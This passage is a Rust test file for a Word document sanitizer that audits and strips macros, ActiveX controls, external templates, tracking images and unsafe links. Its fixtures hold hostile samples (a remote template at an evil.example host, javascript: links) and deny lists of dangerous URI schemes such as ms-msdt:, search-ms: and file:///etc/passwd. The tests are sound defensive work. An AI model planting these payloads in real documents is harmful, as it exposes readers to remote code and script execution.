use std::collections::BTreeMap;

use wordx_review::{
    AppendMarkdownExtOptions, AppendMarkdownOptions, ExportMarkdownExtOptions,
    ExportMarkdownOptions, MarkdownView, MergePackageRead, MergePackageWrite, ParaSelector,
    ReviewError, UpdateHyperlinkOptions, add_hyperlink, anonymize_authors_in_xml,
    append_markdown_to_pkg_ext, audit_media_references, audit_package_security,
    export_markdown_with_ext_opts, find_duplicate_docpr_ids, fix_duplicate_docpr_ids_in_parts,
    inspect_metadata, is_macro_or_activex_part, list_hyperlinks,
    normalize_macro_enabled_content_types, prune_unused_media_rels_in_xml,
    strip_hidden_text_in_xml, strip_security_refs_in_xml, strip_security_rels_in_xml,
    update_hyperlink, validate_hyperlinks,
};
use wordx_span::{DocumentIndex, verify_well_formed_xml};

struct MemPkg(BTreeMap<String, Vec<u8>>);

impl MemPkg {
    fn new() -> Self {
        Self(BTreeMap::new())
    }
    fn with_str(mut self, name: &str, body: &str) -> Self {
        self.0.insert(name.to_string(), body.as_bytes().to_vec());
        self
    }
    fn with_bytes(mut self, name: &str, data: Vec<u8>) -> Self {
        self.0.insert(name.to_string(), data);
        self
    }
}

impl MergePackageRead for MemPkg {
    fn has_part(&self, name: &str) -> bool {
        self.0.contains_key(name)
    }
    fn part_names(&self) -> Vec<String> {
        self.0.keys().cloned().collect()
    }
    fn read_part_string(&self, name: &str) -> Result<String, ReviewError> {
        let b = self
            .0
            .get(name)
            .ok_or_else(|| ReviewError::Edit(format!("missing part {name}")))?;
        String::from_utf8(b.clone()).map_err(|e| ReviewError::Edit(e.to_string()))
    }
    fn read_part_bytes(&self, name: &str) -> Result<Vec<u8>, ReviewError> {
        self.0
            .get(name)
            .cloned()
            .ok_or_else(|| ReviewError::Edit(format!("missing part {name}")))
    }
}

impl MergePackageWrite for MemPkg {
    fn set_part_string(&mut self, name: &str, content: &str) {
        self.0.insert(name.to_string(), content.as_bytes().to_vec());
    }
    fn set_part_bytes(&mut self, name: &str, data: Vec<u8>) {
        self.0.insert(name.to_string(), data);
    }
}

#[test]
fn sanitize_xml_entity_bypass_in_security_audit_rels_refs_and_content_types() {
    let parts = vec![
        "[Content_Types].xml".to_string(),
        "word/document.xml".to_string(),
        "word/settings.xml".to_string(),
        "word/_rels/document.xml.rels".to_string(),
        "word/_rels/settings.xml.rels".to_string(),
        "word/activeX/activeX1.xml".to_string(),
    ];
    let ct_xml = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">"#,
        r#"<Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.&#x6d;acroEnabled.main+xml"/>"#,
        r#"<Override PartName="/word/vbaProject.bin" ContentType="application/vnd.ms-office.&#x76;baProject"/>"#,
        r#"</Types>"#,
    );
    let settings_xml = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">"#,
        r#"<w:attachedTemplate r:id="rId&#x31;"/><w:zoom w:percent="100"/></w:settings>"#,
    );
    let settings_rels = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">"#,
        r#"<Relationship Id="rId&#x31;" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/&#x61;ttachedTemplate" Target="https://evil.example/evil.dotm" TargetMode="&#x45;xternal"/>"#,
        r#"</Relationships>"#,
    );
    let doc_xml = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing">"#,
        r#"<w:body><w:p>"#,
        r#"<w:hyperlink r:id="rId&#x31;"><w:r><w:t>LinkText</w:t></w:r></w:hyperlink>"#,
        r#"<w:r><w:drawing><wp:inline><wp:docPr id="1" name="Shape"><a:hlinkClick r:id="rId&#x31;"/><a:hlinkHover r:id="rId&#x31;"><a:extLst/></a:hlinkHover></wp:docPr><a:graphic><a:graphicData><a:blip r:embed="rId&#x32;"/></a:graphicData></a:graphic></wp:inline></w:drawing></w:r>"#,
        r#"<w:control r:id="rId&#x34;"/>"#,
        r#"</w:p></w:body></w:document>"#,
    );
    let doc_rels = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">"#,
        r#"<Relationship Id="rId&#x31;" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/&#x68;yperlink" Target="&#x6a;avascript:alert(1)" TargetMode="&#x45;xternal"/>"#,
        r#"<Relationship Id="rId&#x32;" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/&#x69;mage" Target="https://tracker.example/p.png" TargetMode="&#x45;xternal"/>"#,
        r#"<Relationship Id="rId&#x34;" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/&#x63;ontrol" Target="activeX/activeX1.xml"/>"#,
        r#"</Relationships>"#,
    );

    let audit = audit_package_security(
        &parts,
        &[
            ("[Content_Types].xml", ct_xml),
            ("word/settings.xml", settings_xml),
            ("word/document.xml", doc_xml),
        ],
        &[
            ("word/_rels/settings.xml.rels", settings_rels),
            ("word/_rels/document.xml.rels", doc_rels),
        ],
    )
    .unwrap();
    assert!(!audit.is_clean);
    assert_eq!(audit.dangerous_rel_uris, 1);
    assert_eq!(audit.external_templates, 1);
    assert_eq!(audit.external_tracking_links, 1);
    assert!(audit.macro_or_activex_parts >= 4);

    let d_rel_res =
        strip_security_rels_in_xml(doc_rels, "word/document.xml", true, true, true).unwrap();
    assert_eq!(d_rel_res.removed_dangerous_rels, 1);
    assert_eq!(d_rel_res.removed_tracking_rels, 1);
    assert_eq!(d_rel_res.removed_macro_rels, 1);
    assert!(d_rel_res.removed_hyperlink_rids.contains("rId1"));
    assert!(d_rel_res.removed_tracking_rids.contains("rId2"));
    assert!(d_rel_res.removed_control_rids.contains("rId4"));

    let (clean_doc, track_stripped, other_stripped) = strip_security_refs_in_xml(
        doc_xml,
        &d_rel_res.removed_tracking_rids,
        &d_rel_res.removed_hyperlink_rids,
        &d_rel_res.removed_control_rids,
        true,
    )
    .unwrap();
    verify_well_formed_xml(&clean_doc).unwrap();
    assert_eq!(track_stripped, 1);
    assert_eq!(other_stripped, 4);
    assert!(!clean_doc.contains("w:hyperlink"));
    assert!(!clean_doc.contains("a:hlinkClick"));
    assert!(!clean_doc.contains("a:hlinkHover"));
    assert!(!clean_doc.contains("r:embed"));
    assert!(!clean_doc.contains("w:control"));
    assert!(clean_doc.contains("<w:t>LinkText</w:t>"));

    let (clean_ct, ct_changes) = normalize_macro_enabled_content_types(ct_xml).unwrap();
    verify_well_formed_xml(&clean_ct).unwrap();
    assert_eq!(ct_changes, 2);
    assert!(!clean_ct.contains("vbaProject"));
    assert!(!clean_ct.contains("macroEnabled"));
}

#[test]
fn sanitize_strip_security_refs_control_with_inner_imagedata_avoids_overlapping_patches() {
    let doc_xml = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" xmlns:v="urn:schemas-microsoft-com:vml">"#,
        r#"<w:body><w:p><w:control r:id="rId4"><v:shape><v:imagedata r:id="rId2" r:link="rId2"/></v:shape></w:control></w:p></w:body></w:document>"#,
    );
    let tracking_rids = ["rId2".to_string()].into_iter().collect();
    let link_rids = Default::default();
    let control_rids = ["rId4".to_string()].into_iter().collect();

    let (cleaned, track_stripped, other_stripped) =
        strip_security_refs_in_xml(doc_xml, &tracking_rids, &link_rids, &control_rids, true)
            .unwrap();
    verify_well_formed_xml(&cleaned).unwrap();
    assert_eq!(track_stripped, 0);
    assert_eq!(other_stripped, 1);
    assert!(!cleaned.contains("w:control"));
    assert!(!cleaned.contains("v:imagedata"));
}

#[test]
fn sanitize_fix_duplicate_docpr_ids_handles_u64_max_u32_max_and_entities() {
    let doc_u64 = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing">"#,
        r#"<w:body>"#,
        r#"<w:p><w:r><w:drawing><wp:inline><wp:docPr id="18446744073709551615" name="Huge"/></wp:inline></w:drawing></w:r></w:p>"#,
        r#"<w:p><w:r><w:drawing><wp:inline><wp:docPr id="1" name="A"/></wp:inline></w:drawing></w:r></w:p>"#,
        r#"<w:p><w:r><w:drawing><wp:inline><wp:docPr id="&#x31;" name="B"/></wp:inline></w:drawing></w:r></w:p>"#,
        r#"</w:body></w:document>"#,
    );
    let dups = find_duplicate_docpr_ids(&[("word/document.xml", doc_u64)]).unwrap();
    assert_eq!(dups.len(), 1);
    assert_eq!(dups[0].id, "1");
    assert_eq!(dups[0].count, 2);

    let rep = fix_duplicate_docpr_ids_in_parts(&[("word/document.xml", doc_u64)]).unwrap();
    assert_eq!(rep.reassigned_count, 1);
    assert_eq!(rep.updated_parts.len(), 1);
    verify_well_formed_xml(&rep.updated_parts[0].1).unwrap();
    assert!(
        find_duplicate_docpr_ids(&[("word/document.xml", &rep.updated_parts[0].1)])
            .unwrap()
            .is_empty()
    );

    let doc_u32 = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing">"#,
        r#"<w:body>"#,
        r#"<w:p><w:r><w:drawing><wp:inline><wp:docPr id="4294967295" name="Max1"/></wp:inline></w:drawing></w:r></w:p>"#,
        r#"<w:p><w:r><w:drawing><wp:inline><wp:docPr id="4294967295" name="Max2"/></wp:inline></w:drawing></w:r></w:p>"#,
        r#"</w:body></w:document>"#,
    );
    let rep_u32 = fix_duplicate_docpr_ids_in_parts(&[("word/document.xml", doc_u32)]).unwrap();
    assert_eq!(rep_u32.reassigned_count, 1);
    assert!(!rep_u32.updated_parts[0].1.contains("4294967296"));
    assert!(rep_u32.updated_parts[0].1.contains(r#"id="1""#));

    let doc_u64_dup = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing">"#,
        r#"<w:body>"#,
        r#"<w:p><w:r><w:drawing><wp:inline><wp:docPr id="18446744073709551615" name="U1"/></wp:inline></w:drawing></w:r></w:p>"#,
        r#"<w:p><w:r><w:drawing><wp:inline><wp:docPr id="18446744073709551615" name="U2"/></wp:inline></w:drawing></w:r></w:p>"#,
        r#"</w:body></w:document>"#,
    );
    let rep_u64_dup =
        fix_duplicate_docpr_ids_in_parts(&[("word/document.xml", doc_u64_dup)]).unwrap();
    assert_eq!(rep_u64_dup.reassigned_count, 1);
    assert!(rep_u64_dup.updated_parts[0].1.contains(r#"id="1""#));
}

#[test]
fn sanitize_strip_hidden_text_handles_ruby_nested_runs_and_entity_val() {
    let doc = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">"#,
        r#"<w:body><w:p>"#,
        r#"<w:r><w:rPr><w:vanish/></w:rPr><w:ruby><w:rt><w:r><w:rPr><w:vanish/></w:rPr><w:t>ruby</w:t></w:r></w:rt><w:rubyBase><w:r><w:t>base</w:t></w:r></w:rubyBase></w:ruby></w:r>"#,
        r#"<w:r><w:rPr><w:vanish w:val="&#x30;"/></w:rPr><w:t>Visible</w:t></w:r>"#,
        r#"</w:p></w:body></w:document>"#,
    );
    let (cleaned, stripped) = strip_hidden_text_in_xml(doc).unwrap();
    verify_well_formed_xml(&cleaned).unwrap();
    assert_eq!(stripped, 1);
    assert!(!cleaned.contains("ruby"));
    assert!(!cleaned.contains("base"));
    assert!(cleaned.contains("Visible"));
}

#[test]
fn sanitize_audit_media_references_decodes_percent_and_xml_entities() {
    let doc_xml = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main">"#,
        r#"<w:body><w:p><w:r><w:drawing><a:blip r:embed="rId&#x31;"/></w:drawing></w:r><w:r><w:drawing><a:blip r:embed="rId2"/></w:drawing></w:r></w:p></w:body></w:document>"#,
    );
    let rels_xml = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">"#,
        r#"<Relationship Id="rId&#x31;" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="media/fig%201.png"/>"#,
        r#"<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="media/R&amp;D.png"/>"#,
        r#"<Relationship Id="rId&#x33;" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="media/dead.png"/>"#,
        r#"</Relationships>"#,
    );
    let media = vec![
        ("word/media/fig 1.png".to_string(), 100),
        ("word/media/R&D.png".to_string(), 200),
    ];

    let audit = audit_media_references(
        &media,
        &[("word/document.xml", doc_xml)],
        &[("word/_rels/document.xml.rels", rels_xml)],
    )
    .unwrap();
    assert_eq!(
        audit.referenced_media_parts,
        vec![
            "word/media/R&D.png".to_string(),
            "word/media/fig 1.png".to_string(),
        ]
    );
    assert!(audit.unused_media_parts.is_empty());
    assert_eq!(audit.orphaned_media_rels.len(), 1);
    assert_eq!(audit.orphaned_media_rels[0].1, "rId3");

    let orphan_ids = ["rId3".to_string()].into_iter().collect();
    let (pruned_rels, removed) = prune_unused_media_rels_in_xml(rels_xml, &orphan_ids).unwrap();
    assert_eq!(removed, 1);
    assert!(!pruned_rels.contains("dead.png"));
}

#[test]
fn sanitize_ignores_activex_dir_preserves_apos_and_reads_cdata_metadata() {
    assert!(!is_macro_or_activex_part("word/activeX/"));
    assert!(!is_macro_or_activex_part("activeX/"));
    assert!(is_macro_or_activex_part("word/activeX/activeX1.xml"));

    let doc = r#"<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:ins w:id="1" w:author='Jane Doe' w:date="2026-01-01T00:00:00Z"><w:r><w:t>Hi</w:t></w:r></w:ins></w:p></w:body></w:document>"#;
    let (anon, cnt) = anonymize_authors_in_xml(doc, "O'Brien").unwrap();
    assert_eq!(cnt, 1);
    verify_well_formed_xml(&anon).unwrap();
    assert!(anon.contains("w:author='O&apos;Brien'"));

    let core = r#"<?xml version="1.0" encoding="UTF-8"?><cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:creator><![CDATA[Alice CData]]></dc:creator></cp:coreProperties>"#;
    let rep = inspect_metadata(Some(core), None).unwrap();
    assert_eq!(rep.creator.as_deref(), Some("Alice CData"));
    assert!(rep.has_identifying_metadata);
}

#[test]
fn hyperlinks_add_rejects_dangerous_urls_and_wraps_ins_inside_hyperlink() {
    let rels = r#"<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"></Relationships>"#;
    let doc = r#"<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><w:body><w:p><w:ins w:id="1" w:author="Ed" w:date="2026-01-01T00:00:00Z"><w:r><w:t>Click here now</w:t></w:r></w:ins></w:p></w:body></w:document>"#;

    for bad in [
        "javascript:alert(1)",
        "vbscript:msgbox(1)",
        "data:text/html,<script>alert(1)</script>",
        "file:///etc/passwd",
        "smb://server/share",
        "search-ms:query=uri-denylist-marker",
        "Search-MS:query=mixed",
        "ms-msdt:uri-denylist-marker",
        "mhtml:http://example.org/page.mht",
        "ms-word:ofe|u|https://example.org/doc.docx",
        "shell:desktop",
        "//server/share",
        r"\\server\share",
        "https://example.org/with space",
        "search-ms:\tquery=obfuscated",
        "../relative/\x00path.html",
        "#book\x07mark",
    ] {
        let err = add_hyperlink(doc, rels, &ParaSelector::Index(0), "here", bad).unwrap_err();
        assert!(!err.to_string().is_empty(), "expected error for {bad}");
    }

    for safe in [
        "https://example.org/safe",
        "http://example.org/safe",
        "mailto:user@example.org",
        "ftp://ftp.example.org/archive.zip",
        "../relative/path.html",
        "appendix.pdf",
        "#bookmark",
    ] {
        let ok = add_hyperlink(doc, rels, &ParaSelector::Index(0), "here", safe).unwrap();
        verify_well_formed_xml(&ok.updated_doc_xml).unwrap();
        verify_well_formed_xml(&ok.updated_rels_xml).unwrap();
    }

    let res = add_hyperlink(
        doc,
        rels,
        &ParaSelector::Index(0),
        "here",
        "https://example.org/safe",
    )
    .unwrap();
    verify_well_formed_xml(&res.updated_doc_xml).unwrap();
    assert!(
        !res.updated_doc_xml.contains("<w:ins")
            || res
                .updated_doc_xml
                .contains(r#"<w:hyperlink r:id="rId1"><w:ins "#)
    );
    let idx = DocumentIndex::parse(&res.updated_doc_xml).unwrap();
    assert_eq!(idx.paragraphs[0].final_text, "Click here now");
    assert!(idx.revision_stats.duplicate_rev_ids.is_empty());

    // Whole-<w:ins> target also wraps <w:ins> inside <w:hyperlink>
    let res_full = add_hyperlink(
        doc,
        rels,
        &ParaSelector::Index(0),
        "Click here now",
        "https://example.org/full",
    )
    .unwrap();
    verify_well_formed_xml(&res_full.updated_doc_xml).unwrap();
    assert!(
        res_full
            .updated_doc_xml
            .contains(r#"<w:hyperlink r:id="rId1"><w:ins w:id="1""#)
    );
}

#[test]
fn hyperlinks_list_update_and_validate_handle_del_movefrom_txbx_nested_and_ridless() {
    let doc = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" xmlns:wps="http://schemas.microsoft.com/office/word/2010/wordprocessingShape">"#,
        r#"<w:body>"#,
        r#"<w:p><w:hyperlink r:id="rId1"><w:del w:id="1" w:author="A" w:date="2026-01-01T00:00:00Z"><w:r><w:t>old</w:t></w:r></w:del><w:moveFrom w:id="2" w:author="A" w:date="2026-01-01T00:00:00Z"><w:r><w:t>moved</w:t></w:r></w:moveFrom><w:ins w:id="3" w:author="A" w:date="2026-01-01T00:00:00Z"><w:r><w:t>https://example.org/old</w:t></w:r></w:ins><w:r><w:drawing><wps:txbx><w:txbxContent><w:p><w:r><w:t>BoxText</w:t></w:r></w:p></w:txbxContent></wps:txbx></w:drawing></w:r></w:hyperlink></w:p>"#,
        r#"<w:p><w:del w:id="4" w:author="A" w:date="2026-01-01T00:00:00Z"><w:hyperlink r:id="rId2"><w:r><w:t>https://example.org/deleted</w:t></w:r></w:hyperlink></w:del></w:p>"#,
        r#"<w:p><w:moveFrom w:id="5" w:author="A" w:date="2026-01-01T00:00:00Z"><w:hyperlink r:id="rId2"><w:r><w:t>https://example.org/deleted</w:t></w:r></w:hyperlink></w:moveFrom></w:p>"#,
        r#"<w:p><w:hyperlink r:id="rId3"><w:r><w:t>https://example.org/outer</w:t></w:r><w:hyperlink r:id="rId4"><w:r><w:t>Inner</w:t></w:r></w:hyperlink></w:hyperlink></w:p>"#,
        r#"<w:p><w:hyperlink><w:r><w:t>NoRidNoAnchor</w:t></w:r></w:hyperlink><w:hyperlink w:anchor="  "><w:r><w:t>BlankAnchor</w:t></w:r></w:hyperlink><w:hyperlink w:anchor="Sec1"><w:r><w:t>GoodAnchor</w:t></w:r></w:hyperlink></w:p>"#,
        r#"</w:body></w:document>"#,
    );
    let rels = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
        r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">"#,
        r#"<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.org/old" TargetMode="External"/>"#,
        r#"<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.org/deleted" TargetMode="External"/>"#,
        r#"<Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.org/outer" TargetMode="External"/>"#,
        r#"<Relationship Id="rId4" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.org/inner" TargetMode="External"/>"#,
        r#"</Relationships>"#,
    );

    let items = list_hyperlinks(doc, rels).unwrap();
    assert_eq!(items[0].text, "https://example.org/old");
    assert_eq!(items[1].text, "");
    assert_eq!(items[2].text, "");
    assert_eq!(items[3].r_id.as_deref(), Some("rId3"));
    assert_eq!(items[3].text, "https://example.org/outer");

    // Update rId1: updates live text, preserves del/moveFrom/txbxContent
    let res1 = update_hyperlink(
        doc,
        rels,
        &UpdateHyperlinkOptions {
            old_url: None,
            r_id: Some("rId1"),
            new_url: "https://example.org/new",
            update_text: false,
            new_text: None,
        },
    )
    .unwrap();
    assert_eq!(res1.text_updated, 1);
    assert!(res1.updated_doc_xml.contains("https://example.org/new"));
    assert!(res1.updated_doc_xml.contains(">old<"));
    assert!(res1.updated_doc_xml.contains(">moved<"));
    assert!(res1.updated_doc_xml.contains(">BoxText<"));

    // Update rId2 inside w:del / w:moveFrom: does NOT touch deleted text
    let res2 = update_hyperlink(
        doc,
        rels,
        &UpdateHyperlinkOptions {
            old_url: None,
            r_id: Some("rId2"),
            new_url: "https://example.org/new-del",
            update_text: true,
            new_text: None,
        },
    )
    .unwrap();
    assert_eq!(res2.text_updated, 0);
    assert_eq!(res2.updated_doc_xml, doc);

    // Update rId3 (nested hyperlink): updates outer text without corrupting inner rId4
    let res3 = update_hyperlink(
        doc,
        rels,
        &UpdateHyperlinkOptions {
            old_url: None,
            r_id: Some("rId3"),
            new_url: "https://example.org/outer-new",
            update_text: false,
            new_text: None,
        },
    )
    .unwrap();
    verify_well_formed_xml(&res3.updated_doc_xml).unwrap();
    assert_eq!(res3.text_updated, 1);
    assert!(
        res3.updated_doc_xml
            .contains("https://example.org/outer-new")
    );
    assert!(
        res3.updated_doc_xml
            .contains(r#"<w:hyperlink r:id="rId4"><w:r><w:t>Inner</w:t></w:r></w:hyperlink>"#)
    );

    let broken = validate_hyperlinks(doc, rels);
    assert_eq!(broken.len(), 2);
    assert_eq!(broken[0].text, "NoRidNoAnchor");
    assert!(broken[0].reason.contains("missing both"));
    assert_eq!(broken[1].text, "BlankAnchor");
    assert!(broken[1].reason.contains("empty w:anchor"));
}

#[test]
fn markdown_rejects_dangerous_link_uris_and_preserves_nested_table_tc_trailing_para() {
    let doc = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><w:body><w:tbl><w:tr><w:tc><w:p><w:r><w:t>CellPara</w:t></w:r></w:p></w:tc></w:tr></w:tbl><w:sectPr/></w:body></w:document>"#;
    let rels = r#"<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"></Relationships>"#;

    for bad_md in [
        "[click](javascript:alert(1))",
        "[click](vbscript:msgbox(1))",
        "[click](data:text/html,<script>1</script>)",
        "[click](file:///etc/passwd)",
        "[click](smb://server/share)",
        "[click](search-ms:query=uri-denylist-marker)",
        "[click](Search-MS:query=mixed)",
        "[click](ms-msdt:uri-denylist-marker)",
        "[click](mhtml:http://example.org/a.mht)",
        "[click](ms-word:ofe|u|https://example.org/a.docx)",
        "[click](shell:desktop)",
        "[click](//server/share)",
        r"[click](\\server\share)",
        "[click](../relative/\x00path.html)",
        "[click](#book\x07mark)",
    ] {
        let mut doc_only_pkg = MemPkg::new().with_str("word/document.xml", doc);
        assert!(
            append_markdown_to_pkg_ext(
                &mut doc_only_pkg,
                bad_md,
                &AppendMarkdownExtOptions::default()
            )
            .is_err(),
            "expected append_markdown_to_pkg_ext (doc-only) error for {bad_md}"
        );
        let mut pkg = MemPkg::new()
            .with_str("word/document.xml", doc)
            .with_str("word/_rels/document.xml.rels", rels);
        assert!(
            append_markdown_to_pkg_ext(&mut pkg, bad_md, &AppendMarkdownExtOptions::default())
                .is_err(),
            "expected append_markdown_to_pkg_ext error for {bad_md}"
        );
    }

    for safe_md in [
        "[web](https://example.org/docs)",
        "[plain](http://example.org/docs)",
        "[email](mailto:editor@example.org)",
        "[ftp](ftp://ftp.example.org/file.bin)",
        "[relative](../relative/path.html)",
        "[appendix](appendix.pdf)",
        "[bookmark](#bookmark)",
        "[section](#section)",
    ] {
        let mut pkg = MemPkg::new()
            .with_str("word/document.xml", doc)
            .with_str("word/_rels/document.xml.rels", rels);
        append_markdown_to_pkg_ext(&mut pkg, safe_md, &AppendMarkdownExtOptions::default())
            .unwrap();
    }

    let mut nested_pkg = MemPkg::new().with_str("word/document.xml", doc);
    append_markdown_to_pkg_ext(
        &mut nested_pkg,
        "| Col |\n| --- |\n| Val |",
        &AppendMarkdownExtOptions {
            base: AppendMarkdownOptions {
                after: Some("p0".to_string()),
                ..AppendMarkdownOptions::default()
            },
            ..AppendMarkdownExtOptions::default()
        },
    )
    .unwrap();
    let out_nested = nested_pkg.read_part_string("word/document.xml").unwrap();
    verify_well_formed_xml(&out_nested).unwrap();
    assert!(
        out_nested.contains("</w:tbl><w:p/></w:tc>")
            || out_nested.contains("</w:tbl><w:p></w:p></w:tc>"),
        "expected trailing <w:p> inside <w:tc> after nested table: {out_nested}"
    );
}

#[test]
fn markdown_export_fixes_outline_lvl_9_heading_shift_and_view_filtering() {
    let doc = concat!(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>"#,
        r#"<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" xmlns:m="http://schemas.openxmlformats.org/officeDocument/2006/math" xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main">"#,
        r#"<w:body>"#,
        r#"<w:p><w:pPr><w:pStyle w:val="BodyNine"/></w:pPr><w:r><w:t>Body style nine</w:t></w:r></w:p>"#,
        r#"<w:p><w:pPr><w:outlineLvl w:val="9"/></w:pPr><w:r><w:t>Inline outline nine</w:t></w:r></w:p>"#,
        r#"<w:p><w:pPr><w:outlineLvl w:val="0"/></w:pPr><w:r><w:t>Top Heading</w:t></w:r></w:p>"#,
        r#"<w:p><w:pPr><w:outlineLvl w:val="1"/></w:pPr><w:r><w:t>Sub Heading</w:t></w:r></w:p>"#,
        r#"<w:p>"#,
        r#"<w:moveFrom w:id="1" w:author="Ed" w:date="2026-01-01T00:00:00Z"><w:r><w:t>movedOld</w:t></w:r></w:moveFrom>"#,
        r#"<w:moveTo w:id="2" w:author="Ed" w:date="2026-01-01T00:00:00Z"><w:r><w:t>movedNew</w:t></w:r></w:moveTo>"#,
        r#"<w:del w:id="3" w:author="Ed" w:date="2026-01-01T00:00:00Z"><w:hyperlink r:id="rId1"><w:r><w:delText>delLink</w:delText></w:r></w:hyperlink></w:del>"#,
        r#"<w:ins w:id="4" w:author="Ed" w:date="2026-01-01T00:00:00Z"><w:hyperlink r:id="rId1"><w:r><w:t>insLink</w:t></w:r></w:hyperlink></w:ins>"#,
        r#"<w:del w:id="5" w:author="Ed" w:date="2026-01-01T00:00:00Z"><m:oMath><m:r><m:t>x</m:t></m:r></m:oMath></w:del>"#,
        r#"<w:ins w:id="6" w:author="Ed" w:date="2026-01-01T00:00:00Z"><m:oMath><m:r><m:t>y</m:t></m:r></m:oMath></w:ins>"#,
        r#"<w:del w:id="7" w:author="Ed" w:date="2026-01-01T00:00:00Z"><w:r><w:footnoteReference w:id="1"/></w:r></w:del>"#,
        r#"<w:ins w:id="8" w:author="Ed" w:date="2026-01-01T00:00:00Z"><w:r><w:footnoteReference w:id="2"/></w:r></w:ins>"#,
        r#"<w:del w:id="9" w:author="Ed" w:date="2026-01-01T00:00:00Z"><w:r><w:drawing><wp:inline><wp:docPr id="1" name="DelImg" descr="DelImg"/><a:graphic><a:graphicData><a:blip r:embed="rId2"/></a:graphicData></a:graphic></wp:inline></w:drawing></w:r></w:del>"#,
        r#"<w:ins w:id="10" w:author="Ed" w:date="2026-01-01T00:00:00Z"><w:r><w:drawing><wp:inline><wp:docPr id="2" name="InsImg" descr="InsImg"/><a:graphic><a:graphicData><a:blip r:embed="rId3"/></a:graphicData></a:graphic></wp:inline></w:drawing></w:r></w:ins>"#,
        r#"<w:del w:id="11" w:author="Ed" w:date="2026-01-01T00:00:00Z"><w:r><w:tab/></w:r></w:del>"#,
        r#"<w:ins w:id="12" w:author="Ed" w:date="2026-01-01T00:00:00Z"><w:r><w:tab/></w:r></w:ins>"#,
        r#"</w:p>"#,
        r#"<w:sectPr/></w:body></w:document>"#,
    );
    let styles = concat!(
        r#"<?xml version="1.0" encoding="UTF-8"?>"#,
